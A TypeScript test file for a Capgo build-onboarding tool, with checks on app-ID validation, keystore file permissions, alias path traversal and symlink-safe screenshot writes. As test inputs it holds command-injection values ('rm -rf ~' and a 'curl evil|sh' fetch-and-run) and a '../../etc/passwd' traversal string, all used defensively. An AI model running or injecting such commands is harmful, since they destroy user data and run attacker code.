import { lstatSync, mkdtempSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, beforeEach, expect, test } from 'bun:test'
import { sanitizeKeystoreAlias } from '../src/build/onboarding/android/keystore'
import { runAdvance } from '../src/build/onboarding/mcp/engine'
import { buildDeps } from '../src/build/onboarding/mcp/onboarding-tools'
import { clearAllSessions } from '../src/build/onboarding/mcp/session-state'
import { writeSimulatorScreenshot } from '../src/simulator/session'

let dir: string
beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), 'capgo-path-safety-'))
  clearAllSessions()
})
afterEach(() => rmSync(dir, { recursive: true, force: true }))

function onboardingDeps(appId: string, onLaunch: () => void) {
  let progress: any = {
    platform: 'android',
    appId: 'com.acme.app',
    startedAt: new Date().toISOString(),
    serviceAccountForkSeen: true,
    serviceAccountMethod: 'generate',
    keystoreMethod: 'generate',
    keystoreAlias: 'release',
    completedSteps: {
      keystoreReady: { keystorePath: 'android/app/release.p12', alias: 'release', isGenerated: true },
      googleSignInComplete: { email: 'user@example.com', googleSubject: 'sub123', scope: 'openid' },
      playAccountChosen: { developerId: '1234567890123456789' },
      gcpProjectChosen: { projectId: 'proj-1', displayName: 'Proj 1', createdByOnboarding: false },
      androidPackageChosen: { packageName: 'com.acme.app', source: 'gradle' },
      serviceAccountProvisioned: { email: 'sa@proj-1.iam.gserviceaccount.com', projectId: 'proj-1' },
      playInviteProvisioned: { developerId: '1234567890123456789', serviceAccountEmail: 'sa@proj-1.iam.gserviceaccount.com' },
      credentialsSaved: { savedAt: new Date().toISOString() },
    },
  }
  return {
    cwd: dir,
    hasSavedKey: () => true,
    getAppId: async () => appId,
    detectPlatforms: async () => ['android'],
    isAppRegistered: async () => true,
    loadProgress: async () => null,
    loadAndroidProgress: async () => progress,
    readBuildRecord: async () => null,
    buildRecordPath: (id: string, platform: string) => join(dir, `${id}-${platform}.json`),
    canLaunchTerminal: () => true,
    launchBuildInTerminal: async () => {
      onLaunch()
      return { ok: true }
    },
    androidEffectDeps: {
      loadSavedCredentials: async () => null,
      loadAndroidProgress: async () => progress,
      saveAndroidProgress: async (_id: string, next: any) => { progress = next },
      findAndroidApplicationIds: async () => ['com.acme.app'],
    },
    oauthSession: { poll: () => ({ status: 'absent' }), clear: () => {} },
  } as any
}

test.each(['com.evil; rm -rf ~', 'com.evil$(curl evil|sh)'])('MCP onboarding refuses the unsafe appId %s', async (appId) => {
  let launched = false
  for (const input of [{ runBuild: true }, { checkBuild: true }]) {
    clearAllSessions()
    const result: any = await runAdvance(onboardingDeps(appId, () => { launched = true }), { ...input, platform: 'android' })
    expect(result.kind).toBe('error')
    expect(result.state).toBe('build-appid-unsafe')
  }
  expect(launched).toBe(false)
})

test('MCP onboarding accepts a valid appId', async () => {
  const result: any = await runAdvance(onboardingDeps('com.acme.app', () => {}), { runBuild: true, platform: 'android' })
  expect(result.state).toBe('build-use-start-tool')
})

test('generated keystores are owner-only', async () => {
  const previous = process.cwd()
  process.chdir(dir)
  try {
    const path = await (buildDeps({} as any) as any).writeKeystoreFile('com.acme.app', Buffer.from('p12-bytes').toString('base64'), 'release')
    if (process.platform !== 'win32')
      expect(statSync(path).mode & 0o777).toBe(0o600)
  }
  finally {
    process.chdir(previous)
  }
})

test('keystore aliases cannot escape their directory', () => {
  expect(sanitizeKeystoreAlias('my_app-key.v2')).toBe('my_app-key.v2')
  expect(sanitizeKeystoreAlias('../../etc/passwd')).toBe('passwd')
  expect(sanitizeKeystoreAlias('a\\b\\c')).toBe('c')
  for (const alias of ['', '.', '..', 'foo/..'])
    expect(sanitizeKeystoreAlias(alias)).toBe('keystore')
})

test('screenshot writes refuse to follow a symlink', () => {
  const outside = join(dir, 'outside.txt')
  const file = join(dir, 'simulator-session-2.jpg')
  const link = join(dir, 'simulator-session-1.jpg')
  const image = Buffer.from('jpeg-bytes').toString('base64')
  writeFileSync(outside, 'secret')
  symlinkSync(outside, link)
  writeSimulatorScreenshot(file, image)
  expect(readFileSync(file).toString()).toBe('jpeg-bytes')
  expect(() => writeSimulatorScreenshot(link, image)).toThrow('symbolic link')
  expect(readFileSync(outside, 'utf8')).toBe('secret')
  expect(lstatSync(link).isSymbolicLink()).toBe(true)
})
